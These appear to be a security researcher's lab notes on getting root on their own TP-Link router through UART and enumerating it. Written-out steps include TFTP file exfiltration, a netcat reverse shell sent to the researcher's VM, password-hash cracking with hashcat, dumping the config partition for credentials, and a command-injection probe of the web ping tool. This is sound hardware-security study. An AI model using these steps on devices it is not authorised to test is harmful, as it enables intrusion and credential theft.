**Notes:** For more background info see
[[001d-USB-passthrough]]
[[002a-how-to-USB-to-serial-adapter (UART)]]
[[002b-how-to-UART-live-enum-MPU]]
[[002c-file-systems]]
[[002g-check-ps-and-netstat]]
[[002e-transferring-files-TFTP]]
[[002j-bridged-mode]]
[[002i-how-to-console-logging]]
003 bootloader firmware fundamentals

# UART shell and live enumeration
## Summary
- I used a USB-to-serial adapter to connect the UART interface to the computer and capture/view transmissions (see  [[#connect usb to serial adapter to UART | How to connect]]):
	- looked at boot logs and noted down findings, see [[#enum boot & kernel logs | Boot & Kernel Info]]
	- used TFTP to exfil files & used TFTP to transfer tools onto devices (full MIPS busybox), see [[#transfer files between VM and router | File Transfer]]
	- hunted interesting files and passwords, see [[#enumerate `/var` and find files and passwords | File & Password Hunt]]
	- cracked password hashes, see [[#crack hashes | Crack Hashes]]
	- checked running [[#check out `ps` and `netstat` | Processes and Network Connections]]
	- performed [[#Prompting console messages | Console Logging]] to see what functionality translates to what functions
	- troubleshooting

Findings:
- shell access as root user (**no auth**)
- `rootfs` type is `squashfs` --> extract it, why?
	- because it contains the entire OS of the router, including all binaries, config files and scripts
	- once extracted can search for sensitive files (`/etc/passwd `or `/etc/shadow` etc) to find hard-coded credentials
	- can also inspect web server files often in `/www` to find vulnerabilities in the router's management interface
- initialization bin is `/sbin/init` --> grab it and analyze, why?
	- `/sbin/init` is the very first process started by the kernel after booting, acts as master to the system, determines which services start, how the network is initialised, and what security measures are  put in place
	- analyse it with Ghidra or other tools to see how the router starts its services -> possibly find hidden debug modes, undocumented startup scripts, or "backdoor" services that are launched during bootup
- `SPI` flash chip `EN25QX64A` (8MB) --> read ROM, why?
	- SPI flash chip is the "vault" that physically stores the router's persistent data, including bootloader (U-boot), the kernel and the `SquashFS` filesystem
	- I might find firmware updates online, but better to do physical dump of chip which contains the complete image of that specific device:
		- that way I have the exact version running on my hardware (which may be different to what I find online)
		- it may contain unique device data like MAC addresses, serial numbers, or even user-saved settings (like Wi-Fi passwords) that aren't in a generic update file
		- having a full ROM dump allows you to "unbrick" the router if you accidentally break the software while experimenting
- `/etc/init.d/rcS`
	- initialistation script, that sets up other things on the kernel -> investigate further
	- could also possibly modify to call a backdoor etc ?
- config files: `/etc/reduced_data_model.xml` and `/etc/default_config.xml`
	- *can't read (gibberish)* the files might mean they are encrypted?
	- next step: **find which library references those files (that library likely contains the decrypt function)**.
- `/var` or `/var/tmp` folder is **writable** --> good for getting up tools etc
- `var/tmp/dropbear` revealed `dropbear` **password hash** (admin password I set myself for the web internal router portal)
	- cracked it with `hashcat`: (set a simple password to make this work here)
- `passwd` file revealed `admin` password (usually this file does not passwords in it, no idea why this one did)
	- cracked it with `hashcat`: password is `1234`
- `ps`, `netstat` findings: 
	- user `admin` runs everything, which is `root` --> not following least privilege principle
	- non-standard Linux:  `cos` binary -> what is it?
	- `httpd` has past vulnerabilities connected to it -> check later
- `console prompting` findings: --> **note list of functions to reverse later**
	- function that sets up `SSID` and pre-shared key (aka our password)
		- `aol_wlan_ra_setSec` and command running is `iwpriv ra0 set WPAPSK='p''a''s''s'` (individual character escaping of the `SSID`)
	- injection points: system tools on web ui
		- `util_execSystem`: `oal_startPing cmd is "ipping -c 1 -s 64 -w 1 192.168.0.100 -I 192.168.0.1 &"`
		- some input validation: `;echo "hello"` and it pops up an error in the web portal
# Details
## Connect usb-to-serial adapter to UART
- router *unplugged*
- no need to hook up `VCC` as both powered by their own power supply (through jack and USB)
- cross `Tx` and `Rx` wires
> tested connections before connecting to ensure proper voltage, see [[001b-how-to-multimeter]]
- connected adapter to computer  
![Screenshot](images/Pasted%20image%2020250905103936.png)
- USB passthrough to VM, see [[001d-USB-passthrough]]
- need to find name of the `device file`, so my VM can talk to it -> `ls -l /dev/serial/by-id`
- which provided this device name `../../ttyUSB0`   
![Screenshot](images/Pasted%20image%2020250905104042.png)
- or do: `sudo dmesg | grep ttyUSB`
- I used the `screen` tool to connect to it by passing the baud rate
	- `sudo screen /dev/ttyUSB0 115200`
- *then plug in router*
- and I see the boot up  
![Screenshot](images/Pasted%20image%2020250905104719.png)
## Drop into shell
- pressed `Enter` --> *no login, shell access as root user* `echo "$USER"` results in `root`
- checked `ls` and `pwd` and I see the root file system  
![Screenshot|526](images/Pasted%20image%2020250905104815.png)
# Enum boot & kernel logs
- press and hold `Ctrl-a` and then `[` (left square bracket) 
	- this puts me into **copy/scrollback mode** in `screen` and I can scroll up the terminal page
- to **exit copy mode**, press `Esc`
## U-boot version
`U-Boot 1.1.3 (Aug 16 2022 - 12:01:12)`
- old but common (2012) bootloader
	- **weak/no authentication** - just pressed `Enter` and I'm in a (root) shell
`Board: Ralink APSoC DRAM:  32 MB`
- widely used in cheap routers/IoT - public exploits and research already exist:
	- `Ralink RT7628`: CVE-2021-37562 - WPS Protocol Mishandling, CVE-2021-37566 - IEEE 1905 Protocol Out-of-Bounds Write, Multiple Wi-Fi Driver Vulnerabilities (CVE-2022-32656 to CVE-2022-32666)
- `Warning: unrecognized chip ID, please update bootloader! ` 
	→ Suggests the bootloader wasn’t built specifically for this flash chip. 
	- **Could mean debug options left enabled... can I interrupt boot and access U-boot prompt?**
- Google search says: Ralink was bought up by `Mediatek` in 2011 (the CPU chip manufacturer)
	- They probably used the open source U-Boot, forked that (copied it over), modified that to their needs, and that's what that versioning of `Ralink Uboot Version 4.3.0.0` is.
- `Memory map` shows only `~32MB RAM`
	→ **very constrained device **  
![Screenshot](images/Pasted%20image%2020250905110457.png)
![Screenshot|312](images/Pasted%20image%2020250905141624.png)
- further down, there is `option 3`
	- **try interrupt U-boot: to select other boot option and/or to access commands like `tftpboot`, `printenv`, `boot`; lets you dump flash or boot your own kernel, see further down**
- `no initrd`: simpler boot, kernel loads root filesystem directly from flash
- `starting kernel`: that is U-boot handing over control to kernel
- logs after that will be from the Linux kernel (not boot anymore)  
![Screenshot](images/Pasted%20image%2020250905110544.png)
## Kernel version and root file system (RFS) type
- Linux version `2.6.36` built with `buildroot` (2012)
	- `buildroot` is a common open source tool for building Linux kernels
	- old kernel:
		- It is affected by numerous local privilege escalation (LPE), denial of service (DoS), and information leak vulnerabilities, many of which have public exploits:
		- https://www.exploit-db.com/exploits/15150#:~:text=36%2Drc6%20(redhat%20/%20ubuntu%2010.04)%20%2D%20%27pktcdvd%27%20kernel%20memory%20disclosure
		- https://www.exploit-db.com/exploits/15285#:~:text=Linux%20Kernel%202.6.36%2Drc8%20%2D%20%27RDS%20Protocol%27%20Local,CVE%2D2010%2D3904%20.%20local%20exploit%20for%20Linux%20platform.
		- https://www.exploit-db.com/exploits/14814
		- https://www.exploit-db.com/exploits/38454
- CPU architecture: `MIPS` 
- `rootfstype` is `squashfs` (the root file system, RFS), which is a common read only file system for embedded Linux
- `Kernel command line: console=ttyS1,115200 root=/dev/mtdblock2 rootfstype=squashfs init=/sbin/init`
	- root filesystem lives in flash (`mtdblock2`)
	- using read-only, compressed filesystem: `SquashFS`
	- shows initialization bin is `/sbin/init`
	- **Knowing which partition holds root helps later when trying to dump/extract firmware**  
![Screenshot](images/Pasted%20image%2020250905110806.png)
## Flash chip
- `SPI` flash chip `EN25QX64A` (8MB)   
![Screenshot](images/Pasted%20image%2020250905140442.png)
## Partitions and memory location of RFS
Scroll further down
- and I see the partitions:
	- the location of the RFS -> investigate later
	- also config and radio to investigate later
	- `boot` = bootloader U-boot
	- `config` = `nvram` settings (might contain creds, WiFi keys, PPPoE passwords etc), because the main FS is read only, so there must be some writable area in flash somewhere for config changes (aka change admin password etc)
		- check `cat /proc/mtd` and then dump the config partition `dd if=/dev/mtd3 of=/tmp/config.bin` and replace `mtd3` with actual number for `config`; then inspect it with `strings /tmp/config.bin | less`
			- what I might see is plaintext or base64 or XOR'd, but weaker than secure key vault
		- **WHY? if login blocked, dumping config gets you the passwords; can reset passwords without web interface; ISPs often store provisioning info here (TR-069 ACS URL, PPPoE account, VoIP SIP creds).**
	- `radio` = used for WiFi calibration data?  
![Screenshot](images/Pasted%20image%2020250905111021.png)

**What I could do (google):**
- If I get shell access, `cat /proc/mtd` then `dd if=/dev/mtdX of=/tmp/file` to dump partitions.
- Extract config partition — it may contain admin passwords in plaintext or weakly encoded.
## Initialisation script and other config file
scroll further down
- starting pid 29, ... `/etc/init.d/rcS`
	- initialistation script, that sets up other things on the kernel -> investigate further
	- could also possibly modify to call a backdoor etc ?  
![Screenshot|462](images/Pasted%20image%2020250905111206.png)

then there's this:
- `/etc/reduced_data_model.xml`
- that looks like some sort of config file --> investigate further, main config?  
![Screenshot](images/Pasted%20image%2020250905111612.png)

after that there's the router setting itself up
- dhcp DNS, ifconfig, setup wireless, routing etc; 
## Writable folder
- `dropbearkey` that's the ssh running on here
- and it shows where it writes out the key to what location: `-f /var/tmp/dropbear/dropbear_rsa_host_key`
- this indicates that the `/var` or `/var/tmp` folder is *writable* --> good for getting up tools etc  
![Screenshot|1038](images/Pasted%20image%2020250905111410.png)
## Interrupt bootloader
I drop back into the shell (`Esc` copy mode)
- type `reboot`, then `tpltpltpltpltpl` until I managed to interrupt the bootloader and get into a shell with some options (eg dump memory etc); the options and commands I can investigate on U-boot home: 
`https://github.com/u-boot/u-boot`
`https://source.denx.de/u-boot/u-boot`
`https://docs.u-boot.org/en/stable/build/index.html`
- the only command that seems to work is `tftpboot` 

Usually this CLI provides access to tools to read and write to memory, set environment details and gather further information about the board. But in this case, U-Boot has removed this functionality. The only functionality remaining is to perform a `TFTP` boot. This can be done to boot from firmware over the network as a recovery method.
# Enum OS (Linux)
After checking out the boot section, I start enumerating the OS (Linux):
## Transfer files between VM and router
- bring interesting files over to investigate on VM
- bring binaries over to router from VM
- Ensure VM is on the router network; if not, set VM to bridged mode:  see [[002j-bridged-mode]]
### Available binary enum
`cd bin` and `ls`
- I see `ps`, `netstat`, `busybox`   
![Screenshot](images/Pasted%20image%2020250905112936.png)
- checked `busybox` to get into its help screen (version: `1.19.2`)
	- not many binaries there (eg `netcat` is missing), but we have `tftp`  

![Screenshot|612](images/Pasted%20image%2020250905113008.png)
### Bring interesting files for analysis from router to VM via `tftp`
Kali has built-in `tftp` server called `atftpd`
- check its config to see *source/destination folder*: `nano /etc/default/atftpd`
- folder we need to use is `/srv/tftp`  
![Screenshot](images/Pasted%20image%2020250910125738.png)
- check out help page to see flags for `tftp` usage:  
![Screenshot|617](images/Pasted%20image%2020250910125817.png)
- start the server with `sudo atftpd --daemon` (won't see anything, but it starts)  
![Screenshot|618](images/Pasted%20image%2020250910130506.png)
Go to UART shell:
- check out the `/sbin` folder; I see `init`
	- later: analyse and revere engineer it
- `sudo -l /sbin/init -p 192.168.0.100` (or go into `sbin` folder and do: `sudo tftp -l init -p 192.168.0.100`)
	- that's `-l `for local file, `-p` for put, `-g` would be get file and `-r `for remote file  

![Screenshot|615](images/Pasted%20image%2020250910130444.png)
- and if we check back in our Kali in `/srv/tftp` folder, we see it downloaded `init`
- do `file init` to get info on the file (eg it's `LSB executable`, MIPS, etc)  
![Screenshot](images/Pasted%20image%2020250910130329.png)
### Bring binaries from VM to router
Download full busybox on VM:
- go to `busybox.net` > `download binaries`
- the busybox version of my router is 1.19.2
- the correct binary is the: `busybox-mipsel` and `el` refers to `little endian`
	- I saw that during enum?? when copying over the `init` binary and looking at `file init` and it said `little endian` (LSB)
	- `MIPS` is unique as it can be set to either Little or Big endian, other architectures it's fixed
- right click, copy link, go to command line, `cd /srv/tftp` and  `sudo wget <link>` and download binary

Back to bridge mode and hook up router/UART shell:
- one tab UART shell: `sudo screen /dev/ttyUSB0` (or whatever the device name is)
- the other tab start `tftp` server: `sudo atftpd --daemon`

Where to put tools
- `ls` shows `/var`
- could just try do `mkdir` or `chmod` on various folder and find out whether I can do that (aka writable)
- or do `mount` to check out available file systems and it confirms `/var` as writable  
![Screenshot](images/Pasted%20image%2020250910130634.png)
- go to `/var/tmp` create tools folder `_tools`, cd into it  
![Screenshot](images/Pasted%20image%2020250910130726.png)
- `tftp -r busybox-mipsel -g 192.168.0.100` and it downloads it onto router
- make it executable with `chmod 777 busybox-mipsel`   
![Screenshot|712](images/Pasted%20image%2020250911093025.png)
- now if you run `busybox` it'll have all the tools available, such as `nc`
### Get nc shell
the usual: listener on Kali: `nc -nvlp 444`
on UART shell connect to it: `./busybox-mipsel nc 192.168.0.100 444 -e /bin/sh`  
![Screenshot|717](images/Pasted%20image%2020250911093817.png)
- those new `busybox` commands are not mapped, so gotta spell it out `./busybox-mipsel`  
![Screenshot](images/Pasted%20image%2020250911093737.png)
## Enumerate `/var` and find files and passwords
### `grep` for `pass`
cd into `/var` and use grep recursively to look through everything from current directory (we are in var)
- `/var/tmp/_tools/busybox-mipsel grep -r 'pass' .`
- if you are in UART shell, go into copy mode to paste this in (`ctrl+SHIFT+D`), I like the `nc` shell, just paste it in
- results:   
![Screenshot|654](images/Pasted%20image%2020250911095007.png)
- we have the `dropbear` passwd which is the `ssh` passwd!
- save the passwd hash and add it to note, and also
- on Kali VM, make a folder for our router `mkdir tp_link_wr841n` adn then `mkdir hashes` and I collect hashes here 
	- `echo "hash" > dropbera.hash`
#### look at `var/tmp/dropbear`
cd into it and `ls` and cat the `dropbearpwd` file to reveal the password (same as when we grepped for it above)  
![Screenshot|287](images/Pasted%20image%2020250911095359.png)

the host keys are not for access, they are for identifying this router, no use for us  
![Screenshot|382](images/Pasted%20image%2020250911095437.png)
### `grep` for `admin`
- `/var/tmp/_tools/busybox-mipsel grep -r 'admin' .`  
![Screenshot|662](images/Pasted%20image%2020250911095210.png)

great finding, not sure why the admin passwd is copied into the var folder
- `$1` means its Unix  MD5 hash, copy it all the way including hash and add it to our hash folder on VM
#### look at the `passwd` file
cat it out
`passwd` files usually don't have passwords in it, but this one does have one for admin
and we also see *users*
- dropbear
- nobody  
![Screenshot|430](images/Pasted%20image%2020250910105910.png)
### `grep` for `root`
I think the below are expected results and normal artifacts of UPnP services running on the router. It just confirms that UPnP is running, it is exposing device description files, files are being generated in /tmp, which is normal. But if I can find credentials or internal IPs inside those XML files, or unsafe permissions, or vulnerabilities such as unauthorised WAN access to UPnP then that would be a finding.
-> check those files see [[#Check out the config/xml files]]  
![Screenshot](images/Pasted%20image%2020250911095804.png)
### `grep` for `api` or `key`
`/var/tmp/_tools/busybox-mipsel grep -r 'api' .`
- nothing here
### `grep` for url endpoints
grep for maybe `.com`
we see some `.xml` files, so tells us we're using xml for config files
-> check those files see [[#Check out the config/xml files]]  
![Screenshot](images/Pasted%20image%2020250911100138.png)

this is not too interesting, but sometimes you can find some interesting subdomains etc
### Find config files
- try find those config files, search for `.config` or `.xml` files etc
`/var/tmp/_tools/busybox-mipsel find -name '*.xml`   
![Screenshot](images/Pasted%20image%2020250911100837.png)

`/var/tmp/_tools/busybox-mipsel find -name '*.conf'`  
![Screenshot|638](images/Pasted%20image%2020250911100753.png)

also search for `.txt` - nothing

looked manually into `upnpd`:  
![Screenshot](images/Pasted%20image%2020250911102357.png)
#### Check out the config/xml files
- can't read (gibberish) the `/etc/default_config.xml` and `/etc/reduced_data_model.xml`
	- Encrypted? Next step: find the library that references those files (it likely contains the decrypt function). See [[003b-how-to-enumerate-root-filesystem]] and [[005-reverse-decrypt-function]]
- the other configs seem just the factory defaults, nothing set in there of interest
- **the `upnpd` config files would be for `UPnP` setup etc, but nothing is set yet, so they are blank**
but try it out and have a look at those
##### .xml files
These are usually **service description files** for protocols like **UPnP**. Some functions:
- Define service types, actions, state variables.
- Used by devices to "advertise" themselves.
- Often found in `miniupnpd`, `igd`, or TR-064 implementations.

| File                                         | Purpose                                                                                       | Comments                                                               |
| -------------------------------------------- | --------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------- |
| `default_config.xml`                         | *Expected* - Base config                                                                      | Might contain default settings — check for default credentials or IPs. |
| `reduced_data_model.xml`                     | Possibly TR-069/064 or data modeling for services                                             | Inspect to see what’s exposed via remote mgmt                          |
| `gateconnSCPD.xml`, `gateicfgSCPD.xml`       | **SCPD = Service Control Protocol Description**. Used in UPnP for describing service actions. | UPnP is infamous for being insecure, especially if not firewalled.     |
| `dummy.xml`                                  | Placeholder? Could be dev leftover                                                            | Check for misconfiguration or if it’s loaded by code.                  |
| `WFADeviceDesc.xml`, `WFAWLANConfigSCPD.xml` | **WFA = WiFi Alliance**, likely related to WPS or Wi-Fi config over UPnP                      | These are sometimes used in exploits of **WPS/UPnP** vulnerabilities.  |
##### .conf files
these are runtime configs - telling daemons like DNS, DHCP, UPnP how to behave

| File                                         | Purpose                                         | Security Relevance                                                                                          |
| -------------------------------------------- | ----------------------------------------------- | ----------------------------------------------------------------------------------------------------------- |
| `upnpd.conf`                                 | UPnP daemon config                              | Look for listening IPs, exposed ports, interface bindings — **critical** if it's binding to WAN.            |
| `resolv.conf`                                | *Expected* - DNS resolver list                  | Normal, but may reveal internal DNS or DNS hijacking setups.                                                |
| `udhcpd.conf`, `udhcpc.conf`                 | *Expected* - DHCP server/client config          | Check for static leases, internal IP ranges, gateway leaks.                                                 |
| `radvd_br0.conf`                             | *Expected* - Router advertisement config (IPv6) | Look for IPv6 exposure — can leak internal topology.                                                        |
| `dhcp6s_br0.conf`                            | IPv6 DHCP config                                | Also helps confirm network structure.                                                                       |
| `cmdxns.conf`, `noipdns.conf`, `dyndns.conf` | Dynamic DNS                                     | Very interesting — look for domain names and credentials. Possible **info leak** or **subdomain takeover**. |
# Crack hashes
## Admin hash
`$1` is Unix MD5
`hashcat --help | grep MD5`
so, mode is `-m 500`
`-a` is the attack mode: `0` is dictionary
`hashcat -m 500 -a 0 admin.hash /usr/share/rockyou.txt `
password is `1234`  
![Screenshot](images/Pasted%20image%2020250911125313.png)

NOTE: didn't work at first, because I didn't copy the `/` at the end of the password ;)
## Dropbear hash
this hash looks like a straight MD5 hash, so that's mode `0`
`hashcat -m 0 -a 0 dropbear.hash /usr/share/rockyou.txt `
might not be able to crack it because:
- that's the admin password I set myself for the web internal router portal, so if it was very secure, can't crack it, if it's weak shit, I can crack it
# Check out `ps` and `netstat`
## ps
- `cd /var/tmp/_tools` and then `./busybox-mipsel ps`
  
![Screenshot](images/Pasted%20image%2020250911102149.png)
![Screenshot|740](images/Pasted%20image%2020250911102216.png)
### ps/netstat findings:
- user `admin` runs everything, which is root
	- not following least priv principle
- look for non-standard linux:
	- `cos` binary
- `dropbear` is being run/executed
	- `dropbear -p 22 -r /var/tmp/dropbear/dropbear_rsa_host_key`
- and other internal binaries for networking are run, too 
	- `dhcp`, `upnp`, etc
- `httpd` which we saw when looking up past vulns
## netstat - check open sockets
- most of the sockets that are open are of no surprise, apart from the `cos` binary which we don't know what it is
- so nothing new, but just good to know how to do this enum
- `./busybox-mipsel netstat -h`
- `./busybox-mipsel netstat -aep`  
![Screenshot](images/Pasted%20image%2020250915102830.png)

![Screenshot](images/Pasted%20image%2020250915102851.png)
# Prompting console messages
- when looking at "unprompted" console log messages, (remember while in UART shell, it keeps popping up) this one repeated: 
	- A repeated call by `[ util_execSystem ]` appears to be indicative of a log from a function in a shared object library.
	- appears to be a system call (c function allowing a sys command to be run; dangerous for command injection if function uses user input)
- tried to prompt for log messages (go into web portal, click on functionality and see log messages to trace back what functionality and specific function belong together --> easier for reversing later)
- some user validation was being performed on the inputs, notably the `SSID` and Password had their individual characters escaped.

**go through console logs, prompt for logs and list the functions I find here**
### Example: Login
on login on web portal:
- `aes_getKey failed #Msg: aes_getKey isn't OK !! no Aes Key and Iv now`
	- what does it mean? defaulting to no encryption? or some sort of preset key?
### Example: set up SSID and pre-shared key
- `util_execSystem`
	- when doing 'quick setup' functions in web portal: shows how our SSID is set: `aol_wlan_ra_setWlanBasicCfg` to call this command `iwpriv ra0 set SSID` and it also shows *individual character escaping* of the SSID
	- same for pre-shared key (aka our password): `aol_wlan_ra_setSec` and command running is `iwpriv ra0 set WPAPSK='p''a''s''s'`
### Example: system tools on web portal (injection points)
ping command: 
- System Tool section - 'Diagnostics' section: allows us to put in IP address/Domain to run a ping command: When I try it out and ping my VM (192.168.0.100), I see in the logs it's done like this:
	- `util_execSystem`: `oal_startPing cmd is "ipping -c 1 -s 64 -w 1 192.168.0.100 -I 192.168.0.1 &"`
	- `ipping` is one of the binaries in busybox
	- so the logs show us what command is being run by the system call
	- I check if there is some validation: input `;echo "hello"` and it pops up an error in the web portal and there seems to be some validation
See `TP-Link-router/007-util_execSystem-command injection`.
# Return bridged-mode back to NAT
[[002j-bridged-mode]]
